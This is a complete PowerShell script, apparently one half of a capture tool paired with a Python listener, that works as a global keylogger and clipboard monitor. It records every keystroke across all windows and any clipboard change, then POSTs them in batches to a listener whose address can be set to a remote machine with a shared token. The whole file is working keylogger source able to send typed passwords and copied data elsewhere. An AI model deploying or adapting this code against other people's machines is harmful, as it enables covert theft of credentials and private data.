<#
.SYNOPSIS
    PowerShell Global Keyboard & Clipboard Capturer
    Captures keystrokes and clipboard changes, sends to Python listener.

.DESCRIPTION
    Based on best practices from open-source keyloggers:
    - Uses GetAsyncKeyState for global capture (works across windows)
    - Proper modifier tracking (Ctrl, Alt, Shift, Win)
    - Debouncing to prevent duplicate events
    - Clipboard monitoring with change detection
    - JSON structured output for reliable parsing

    Run in a separate window:
        python listener.py      # Window 1: Listener
        .\capture.ps1           # Window 2: Capturer

.PARAMETER ServerHost
    IP address or hostname of the listener. First positional argument, and it
    also accepts "host:port" so the port can be given in the same token.
    Aliases: -IP, -Address, -Server. Default 127.0.0.1.

.PARAMETER ServerPort
    The listener's single HTTP port - it serves both the capturer's POSTs
    and the browser view. Second positional argument.
    Alias: -Port. Default 8030. An explicit port always beats one parsed
    out of "host:port".

.PARAMETER Token
    Shared secret, required when the listener runs on another machine (it
    refuses a non-loopback bind without one). Must match the listener's
    --token. Defaults to $env:KEYEXP_TOKEN, which keeps it off the command
    line and out of your shell history.

.PARAMETER ConnectTimeoutMs
    How long to wait for the TCP connection before giving up (default 5000).
    Without it a wrong IP hangs on the OS default of roughly 21 seconds.

.PARAMETER BatchMs
    How often queued events are POSTed, in milliseconds. Default 120.
    Events are also flushed early once 200 are queued.

.PARAMETER PostTimeoutMs
    Per-POST timeout in milliseconds. Default 5000.

.PARAMETER KeyPollMs
    Keyboard poll interval in milliseconds. Default 15.

.PARAMETER ClipPollMs
    Clipboard poll interval in milliseconds. Default 500.

.PARAMETER DebounceMs
    Kept for compatibility and shown in the banner; key de-duplication is now
    done by edge detection in the main loop.

.EXAMPLE
    .\capture.ps1
    Connects to the default http://127.0.0.1:8030.

.EXAMPLE
    .\capture.ps1 192.168.1.50 8030
    Positional: IP first, port second.

.EXAMPLE
    .\capture.ps1 192.168.1.50:8030
    The same target written as host:port.

.EXAMPLE
    .\capture.ps1 -IP 192.168.1.50 -Port 9000 -ConnectTimeoutMs 2000
    Named form, with a shorter connect timeout.

.NOTES
    One port carries everything: the capturer POSTs newline-delimited JSON
    to http://<host>:<port>/ingest, and the same URL opened in a browser is
    the live view. listener.py binds 127.0.0.1 by default - for a
    non-loopback target start it with --host on the receiving machine.
#>

[CmdletBinding()]
param(
    [Parameter(Position = 0)]
    [Alias('IP', 'Address', 'Server')]
    [string]$ServerHost = "127.0.0.1",

    [Parameter(Position = 1)]
    [Alias('Port')]
    [ValidateRange(1, 65535)]
    [int]$ServerPort = 8030,

    [string]$Token = $env:KEYEXP_TOKEN,

    [ValidateRange(100, 120000)]
    [int]$ConnectTimeoutMs = 5000,

    [ValidateRange(10, 10000)]
    [int]$BatchMs = 120,          # how often queued events are POSTed

    [ValidateRange(100, 120000)]
    [int]$PostTimeoutMs = 5000,   # per-POST timeout

    [ValidateRange(1, 1000)]
    [int]$KeyPollMs     = 15,   # Keyboard poll interval (ms)

    [ValidateRange(50, 600000)]
    [int]$ClipPollMs    = 500,  # Clipboard poll interval (ms)

    [int]$DebounceMs    = 60    # Debounce threshold (ms)
)

# Accept "host:port" in the first argument, e.g. .\capture.ps1 10.0.0.5:8030.
# An explicit -ServerPort / -Port wins. IPv6 literals are left untouched:
# the pattern needs a non-colon host and an all-digit tail, so "::1" and
# "fe80::1" never match.
if ($ServerHost -match '^(?<h>[^:\[\]]+):(?<p>\d{1,5})$') {
    if (-not $PSBoundParameters.ContainsKey('ServerPort')) {
        $parsedPort = [int]$Matches['p']
        if ($parsedPort -lt 1 -or $parsedPort -gt 65535) {
            throw "Port '$($Matches['p'])' is out of range (1-65535)."
        }
        $ServerPort = $parsedPort
    }
    $ServerHost = $Matches['h']
}
if ([string]::IsNullOrWhiteSpace($ServerHost)) {
    throw "ServerHost cannot be empty."
}

# ── Load Windows API via P/Invoke ──────────────────────────────────────
$apiCode = @'
using System;
using System.Runtime.InteropServices;

public static class KeyCapture {
    [DllImport("user32.dll")]
    public static extern short GetAsyncKeyState(int vKey);
    
    [DllImport("user32.dll")]
    public static extern bool GetKeyboardState(byte[] keyState);
    
    [DllImport("user32.dll")]
    public static extern short ToAscii(uint virtualKey, uint scanCode,
                                       byte[] keyState, out ushort charBuffer,
                                       uint flags);
    
    [DllImport("user32.dll")]
    public static extern uint MapVirtualKey(uint uCode, uint uMapType);
}
'@
# Only compile the type once per PowerShell session. Re-running the script in
# the same window would otherwise fail with "type name 'KeyCapture' already
# exists" (a loaded type can't be redefined).
if (-not ('KeyCapture' -as [type])) {
    Add-Type -TypeDefinition $apiCode -Language CSharp
}

# ── Virtual Key Constants ──────────────────────────────────────────────
$VK = @{
    LSHIFT    = 0xA0
    RSHIFT    = 0xA1
    LCTRL     = 0xA2
    RCTRL     = 0xA3
    LALT      = 0xA4
    RALT      = 0xA5
    LWIN      = 0x5B
    RWIN      = 0x5C
    ESCAPE    = 0x1B
    TAB       = 0x09
    ENTER     = 0x0D
    BACKSPACE = 0x08
    SPACE     = 0x20
    CAPSLOCK  = 0x14
    NUMLOCK   = 0x90
    SCROLLLOCK= 0x91
    INSERT    = 0x2D
    DELETE    = 0x2E
    HOME      = 0x24
    END       = 0x23
    PAGEUP    = 0x21
    PAGEDOWN  = 0x22
    UP        = 0x26
    DOWN      = 0x28
    LEFT      = 0x25
    RIGHT     = 0x27
    F1        = 0x70
    F2        = 0x71
    F3        = 0x72
    F4        = 0x73
    F5        = 0x74
    F6        = 0x75
    F7        = 0x76
    F8        = 0x77
    F9        = 0x78
    F10       = 0x79
    F11       = 0x7A
    F12       = 0x7B
}

# ── Key Name Lookup ────────────────────────────────────────────────────
$vkNames = @{
    0x08 = "BACKSPACE";  0x09 = "TAB";        0x0D = "ENTER";
    0x10 = "SHIFT";      0x11 = "CTRL";       0x12 = "ALT";
    0x14 = "CAPSLOCK";   0x1B = "ESCAPE";     0x20 = "SPACE";
    0x21 = "PAGEUP";     0x22 = "PAGEDOWN";   0x23 = "END";
    0x24 = "HOME";       0x25 = "LEFT";       0x26 = "UP";
    0x27 = "RIGHT";      0x28 = "DOWN";       0x2D = "INSERT";
    0x2E = "DELETE";     0x5B = "LWIN";       0x5C = "RWIN";
    0x60 = "NUMPAD0";    0x61 = "NUMPAD1";    0x62 = "NUMPAD2";
    0x63 = "NUMPAD3";    0x64 = "NUMPAD4";    0x65 = "NUMPAD5";
    0x66 = "NUMPAD6";    0x67 = "NUMPAD7";    0x68 = "NUMPAD8";
    0x69 = "NUMPAD9";    0x70 = "F1";         0x71 = "F2";
    0x72 = "F3";         0x73 = "F4";         0x74 = "F5";
    0x75 = "F6";         0x76 = "F7";         0x77 = "F8";
    0x78 = "F9";         0x79 = "F10";        0x7A = "F11";
    0x7B = "F12";        0x90 = "NUMLOCK";    0x91 = "SCROLLLOCK";
    0xA0 = "LSHIFT";     0xA1 = "RSHIFT";     0xA2 = "LCTRL";
    0xA3 = "RCTRL";      0xA4 = "LALT";       0xA5 = "RALT";
}

function Get-VkName {
    param([int]$vk)
    if ($vkNames.ContainsKey($vk)) { return $vkNames[$vk] }
    
    # Try character conversion for alphanumeric keys
    $charVal = 0
    $kbState = New-Object byte[] 256
    [void][KeyCapture]::GetKeyboardState($kbState)
    $scan = [KeyCapture]::MapVirtualKey($vk, 0)
    $result = [KeyCapture]::ToAscii($vk, $scan, $kbState, [ref]$charVal, 0)
    
    if ($result -gt 0 -and $charVal -gt 31) {
        return [char]$charVal
    }
    return "0x{0:X2}" -f $vk
}

function Get-ModifierName {
    param([int]$vk)
    switch ($vk) {
        0xA0 { return "LSHIFT" }
        0xA1 { return "RSHIFT" }
        0xA2 { return "LCTRL" }
        0xA3 { return "RCTRL" }
        0xA4 { return "LALT" }
        0xA5 { return "RALT" }
        0x5B { return "LWIN" }
        0x5C { return "RWIN" }
        default { return $null }
    }
}

# ── Clipboard Helper ───────────────────────────────────────────────────
function Get-ClipboardText {
    # Get-Clipboard works in both Windows PowerShell 5.1 and PowerShell 7,
    # and doesn't need a per-call Add-Type or an STA thread like the old
    # [System.Windows.Clipboard] path did.
    try {
        $text = Get-Clipboard -Raw -ErrorAction Stop
        if ($null -eq $text) { return "" }
        return [string]$text
    } catch {
        return ""
    }
}

function Get-ClipboardHash {
    $clipText = Get-ClipboardText
    if ([string]::IsNullOrEmpty($clipText)) {
        return @{ content = ""; hash = 0 }
    }
    # Simple hash based on content length and first few chars
    $hash = 0
    for ($i = 0; $i -lt [Math]::Min($clipText.Length, 100); $i++) {
        $hash = (($hash * 31) + [int]$clipText[$i]) % ([int]::MaxValue)
    }
    return @{ content = $clipText; hash = $hash }
}

# ── HTTP Transport ─────────────────────────────────────────────────────
$baseUrl   = "http://{0}:{1}" -f $ServerHost, $ServerPort
$ingestUrl = "$baseUrl/ingest"
$target    = "{0}:{1}" -f $ServerHost, $ServerPort
Write-Host -NoNewline ("Connecting to {0} ..." -f $ingestUrl)

# Keep-alive means every batch reuses one TCP connection instead of building
# a fresh one, and turning off the 100-continue handshake saves a round trip.
[Net.ServicePointManager]::Expect100Continue = $false
[Net.ServicePointManager]::DefaultConnectionLimit = 8

function Invoke-Ingest {
    param([string]$Body, [int]$TimeoutMs)

    $bytes = [Text.Encoding]::UTF8.GetBytes($Body)
    $req = [Net.WebRequest]::Create($ingestUrl)
    $req.Method        = "POST"
    $req.ContentType   = "application/x-ndjson; charset=utf-8"
    $req.ContentLength = $bytes.Length
    $req.Timeout       = $TimeoutMs
    $req.KeepAlive     = $true
    # The listener refuses a POST without this header, which is what stops a
    # random web page drive-by POSTing junk to a loopback listener.
    $req.Headers.Add("X-Capture", "1")
    if ($Token) { $req.Headers.Add("X-Capture-Token", $Token) }

    $rs = $req.GetRequestStream()
    try { $rs.Write($bytes, 0, $bytes.Length) } finally { $rs.Close() }
    $resp = $req.GetResponse()
    try { [int]$resp.StatusCode } finally { $resp.Close() }
}

# Announce ourselves once, up front. A wrong address or a listener that is
# not running therefore fails HERE with a clear message, instead of silently
# dropping every batch for the rest of the run.
try {
    $hello = '{"type":"status","time":"' +
             (Get-Date -Format 'HH:mm:ss.fff') +
             '","props":{"state":"connected"}}'
    $code = Invoke-Ingest -Body $hello -TimeoutMs $ConnectTimeoutMs
    if ($code -ne 200) { throw "listener answered HTTP $code" }
    Write-Host " OK" -ForegroundColor Green
} catch {
    Write-Host " FAILED" -ForegroundColor Red
    Write-Host "  $($_.Exception.GetBaseException().Message)" -ForegroundColor Red

    # The WebException is wrapped by PowerShell, so reach through to it for
    # the status code rather than reading $_.Exception.Response directly.
    $webEx = $_.Exception.GetBaseException()
    $status = 0
    if ($webEx.PSObject.Properties['Response'] -and $webEx.Response) {
        $status = [int]$webEx.Response.StatusCode
    }

    if ($status -eq 401) {
        # Reachable, but the token was wrong or absent. A bind hint would
        # only mislead here.
        Write-Host "  The listener is running, but rejected this token." -ForegroundColor Yellow
        if (-not $Token) {
            Write-Host "  Pass -Token <secret>, or set `$env:KEYEXP_TOKEN." -ForegroundColor Yellow
        } else {
            Write-Host "  It must match the --token listener.py was started with." -ForegroundColor Yellow
        }
    } else {
        Write-Host "  Ensure listener.py is running and serving $baseUrl"
        Write-Host "  (the same URL opens the live view in a browser)"
        if ($ServerHost -ne "127.0.0.1" -and $ServerHost -ne "localhost") {
            Write-Host "  listener.py binds 127.0.0.1 only by default. On the" -ForegroundColor Yellow
            Write-Host "  receiving machine start it with:" -ForegroundColor Yellow
            Write-Host "    python listener.py --host 0.0.0.0 --port $ServerPort --token <secret>" -ForegroundColor Yellow
        }
    }
    Write-Host "  Press Enter to exit..."
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
    exit 1
}

# ── State Variables ────────────────────────────────────────────────────
$downKeys      = @{}   # vk -> $true when pressed
$prevKeys      = @{}   # previous frame state for transition detection
$modifiers     = @{}   # active modifiers
$lastSendTicks = Get-Date -UFormat "%s"
$clipHash      = 0
$clipLastSend  = Get-Date -UFormat "%s"
$clipDebounce  = 0.3   # seconds debounce for clipboard events
$lastClipPoll  = 0     # TickCount of last clipboard check (for -ClipPollMs throttle)
$captureOn     = $true
$startTicks    = Get-Date -UFormat "%s"
$eventCount    = @{ keys = 0; clipboard = 0 }

# ── Event Queue & Batched Send ─────────────────────────────────────────
# Over the old raw socket each event was one line written immediately. Over
# HTTP a request per keystroke would be wasteful, so events are queued and
# posted in batches: every -BatchMs, or as soon as $BatchMax are waiting.
$script:pending       = New-Object System.Collections.Generic.List[string]
$script:lastFlush     = [Environment]::TickCount
$script:postFailures  = 0
$script:postedBatches = 0
$script:backoffUntil  = 0
$BatchMax = 200    # flush early once this many events are queued
$QueueMax = 5000   # hard cap, so a dead listener cannot eat all memory

function Send-JsonEvent {
    param(
        [string]$type,
        [hashtable]$props
    )

    # Key de-duplication is handled by edge detection in the main loop (we
    # only emit on a press/release transition), so no time-based debounce is
    # applied here -- the old global debounce silently dropped distinct
    # keystrokes typed within DebounceMs of each other.
    #
    # Build the event as an object and let ConvertTo-Json do the escaping.
    # The old hand-built JSON broke on any value containing a backslash or
    # quote (e.g. copying a path like C:\Users\you produced invalid JSON).
    $event = [ordered]@{
        type  = $type
        time  = (Get-Date -Format 'HH:mm:ss.fff')
        props = $props
    }
    # One event per line: the listener splits the posted body on newlines, so
    # no event may contain a raw newline. -Compress guarantees that, and also
    # escapes any newline inside a value.
    $script:pending.Add(($event | ConvertTo-Json -Compress -Depth 4))

    if ($script:pending.Count -ge $BatchMax) { Send-PendingEvents }
}

function Send-PendingEvents {
    param([switch]$Final)

    if ($script:pending.Count -eq 0) { return }

    # A refused or black-holed POST costs seconds, and this runs inside the
    # capture loop, so a dead listener would stall polling on every batch and
    # fast keystrokes would be missed. After a failure, back off and simply
    # keep queueing: events are not lost, they just wait for the next attempt.
    if (-not $Final -and [Environment]::TickCount -lt $script:backoffUntil) {
        if ($script:pending.Count -gt $QueueMax) {
            $script:pending.RemoveRange(0, $script:pending.Count - $QueueMax)
        }
        return
    }

    $batch = $script:pending.ToArray()
    $script:pending.Clear()
    $script:lastFlush = [Environment]::TickCount

    try {
        $null = Invoke-Ingest -Body ($batch -join "`n") -TimeoutMs $PostTimeoutMs
        $script:postFailures = 0
        $script:backoffUntil = 0
        $script:postedBatches++
    } catch {
        $script:postFailures++
        # 0.5s, 1s, 2s, 4s, 8s, then 10s between attempts
        $wait = [Math]::Min(500 * [Math]::Pow(2, [Math]::Min($script:postFailures - 1, 5)), 10000)
        $script:backoffUntil = [Environment]::TickCount + [int]$wait
        # Put the batch back, so a brief hiccup loses nothing - but never let
        # the backlog grow without bound.
        if (-not $Final -and ($script:pending.Count + $batch.Length) -le $QueueMax) {
            $script:pending.InsertRange(0, $batch)
        }
        if ($script:postFailures -eq 1 -or ($script:postFailures % 20) -eq 0) {
            Write-Host ("`n  POST failed ({0}): {1}" -f $script:postFailures,
                        $_.Exception.GetBaseException().Message) -ForegroundColor Yellow
        }
        if ($script:postFailures -ge 40) {
            throw "giving up after $($script:postFailures) failed POSTs - is listener.py still running?"
        }
    }
}

# ── Status Display ─────────────────────────────────────────────────────
$hostWidth = $Host.UI.RawUI.WindowSize.Width
$sep = "=" * [Math]::Min($hostWidth, 70)

Write-Host ""
Write-Host $sep -ForegroundColor Cyan
Write-Host "  PowerShell Keyboard & Clipboard Capturer" -ForegroundColor Cyan
Write-Host "  Posting to: $ingestUrl" -ForegroundColor Cyan
Write-Host "  Browser view: $baseUrl$(if ($Token) { "/?token=$Token" })" -ForegroundColor Cyan
Write-Host "  Batching: every ${BatchMs}ms or ${BatchMax} events" -ForegroundColor Cyan
Write-Host "  Keyboard poll: ${KeyPollMs}ms | Clipboard poll: ${ClipPollMs}ms" -ForegroundColor Cyan
Write-Host "  Debounce: ${DebounceMs}ms | Clipboard debounce: ${clipDebounce}ms" -ForegroundColor Cyan
Write-Host "  Global capture: YES (works across windows)" -ForegroundColor Cyan
Write-Host "  Status: CAPTURE ON" -ForegroundColor Green
Write-Host ""
Write-Host "  Ctrl+C / Ctrl+Break  ->  Exit cleanly" -ForegroundColor White
Write-Host "  ScrollLock           ->  Toggle capture" -ForegroundColor White
Write-Host "  CapsLock             ->  Visual indicator" -ForegroundColor White
Write-Host $sep -ForegroundColor Cyan
Write-Host ""

# ── Main Capture Loop ──────────────────────────────────────────────────
# Track specials/modifiers (from $VK) PLUS the normal typing keys that the
# original list left out entirely: digits 0-9, letters A-Z, and the common
# OEM punctuation keys. Without these the capturer recorded no typed text.
$allVks = @(
    $VK.Values                # specials + modifiers
    0x30..0x39                # 0-9
    0x41..0x5A                # A-Z
    0xBA..0xC0                # ; = , - . / ` (OEM_1..OEM_3)
    0xDB..0xDF                # [ \ ] ' (OEM_4..OEM_8)
) | Select-Object -Unique

Write-Host "Capturing keys globally... Press Ctrl+C to exit.`n"

try {
    while ($true) {
        # Get keyboard state for all tracked keys
        $keyState = New-Object byte[] 256
        [void][KeyCapture]::GetKeyboardState($keyState)
        
        # Track key transitions
        $currentDown = @{}
        foreach ($vk in $allVks) {
            $isDown = ([KeyCapture]::GetAsyncKeyState($vk) -band 0x8000) -ne 0
            $currentDown[$vk] = $isDown
            
            if ($isDown -and ($downKeys[$vk] -eq $null -or $downKeys[$vk] -eq $false)) {
                # Key just pressed
                if ($captureOn) {
                    $vkName = Get-VkName -vk $vk
                    $modList = @()
                    foreach ($mk in $modifiers.Keys) {
                        if ($modifiers[$mk]) {
                            $mName = Get-ModifierName -vk $mk
                            if ($mName) { $modList += $mName }
                        }
                    }
                    
                    Send-JsonEvent -type "key" -props @{
                        key       = $vkName
                        vk        = $vk.ToString()
                        action    = "DOWN"
                        modifiers = "[$($modList -join ',')]"
                    }
                    $eventCount.keys++
                    $downKeys[$vk] = $true
                    $modifiers[$vk] = $true
                }
            }
            elseif (-not $isDown -and ($downKeys[$vk] -ne $null) -and $downKeys[$vk] -eq $true) {
                # Key just released
                if ($captureOn) {
                    $vkName = Get-VkName -vk $vk
                    $modList = @()
                    foreach ($mk in $modifiers.Keys) {
                        if ($modifiers[$mk]) {
                            $mName = Get-ModifierName -vk $mk
                            if ($mName) { $modList += $mName }
                        }
                    }
                    
                    Send-JsonEvent -type "key" -props @{
                        key       = $vkName
                        vk        = $vk.ToString()
                        action    = "UP"
                        modifiers = "[$($modList -join ',')]"
                    }
                    $eventCount.keys++
                    $downKeys[$vk] = $false
                    if ($modList -contains (Get-ModifierName -vk $vk)) {
                        $modifiers[$vk] = $false
                    }
                }
            }
        }
        
        # Check ScrollLock toggle
        $scrollDown = ([KeyCapture]::GetAsyncKeyState(0x91) -band 0x8000) -ne 0
        if ($scrollDown) {
            # Simple toggle on press
            Start-Sleep -Milliseconds 100
            $captureOn = -not $captureOn
            $color = if ($captureOn) { "Green" } else { "Yellow" }
            $status  = if ($captureOn) { "CAPTURE ON" } else { "PAUSED" }
            Write-Host "`r  Status: $status" -ForegroundColor $color -NoNewline
            
            # Wait for release
            while (([KeyCapture]::GetAsyncKeyState(0x91) -band 0x8000) -ne 0) {
                Start-Sleep -Milliseconds 50
            }
            Write-Host ""
        }
        
        # Clipboard monitoring — throttled to once per -ClipPollMs
        # (the old code queried the clipboard on every keyboard poll).
        if ($captureOn -and ([Environment]::TickCount - $lastClipPoll) -ge $ClipPollMs) {
            $lastClipPoll = [Environment]::TickCount
            $currentClip = Get-ClipboardHash
            if ($currentClip.hash -ne $clipHash) {
                $clipText = $currentClip.content
                # Truncate for display
                if ($clipText.Length -gt 200) {
                    $clipText = $clipText.Substring(0, 200) + "..."
                }
                # No manual escaping here: Send-JsonEvent uses ConvertTo-Json,
                # which escapes quotes and backslashes correctly. Escaping by
                # hand as well would double-escape (e.g. a copied " became \").

                Send-JsonEvent -type "clipboard" -props @{
                    content = $clipText
                    length  = $currentClip.content.Length.ToString()
                }
                $clipHash = $currentClip.hash
                $eventCount.clipboard++
            }
        }
        
        # Post whatever is queued once the batch interval has elapsed
        if (([Environment]::TickCount - $script:lastFlush) -ge $BatchMs) {
            Send-PendingEvents
        }
        
        # Update previous state
        $prevKeys = $currentDown.Clone()
        
        # Sleep based on configuration
        Start-Sleep -Milliseconds $KeyPollMs
    }
}
catch [System.Management.Automation.ActionStoppedException] {
    Write-Host ""
    Write-Host "Keyboard interrupt received." -ForegroundColor Yellow
}
catch {
    Write-Host ""
    Write-Host "Error: $_" -ForegroundColor Red
}
finally {
    try {
        # Tell the listener we are going, then push anything still queued.
        Send-JsonEvent -type "status" -props @{ state = "disconnected" }
        Send-PendingEvents -Final
    } catch { }
    
    $endTicks    = [double](Get-Date -UFormat "%s")
    $elapsed     = $endTicks - $startTicks
    Write-Host ""
    Write-Host $sep -ForegroundColor Cyan
    Write-Host "  Keyboard events: $($eventCount.keys)" -ForegroundColor Cyan
    Write-Host "  Clipboard events: $($eventCount.clipboard)" -ForegroundColor Cyan
    Write-Host "  Batches posted: $($script:postedBatches)" -ForegroundColor Cyan
    Write-Host "  Duration: $($elapsed.ToString('F1'))s" -ForegroundColor Cyan
    Write-Host $sep -ForegroundColor Cyan
}
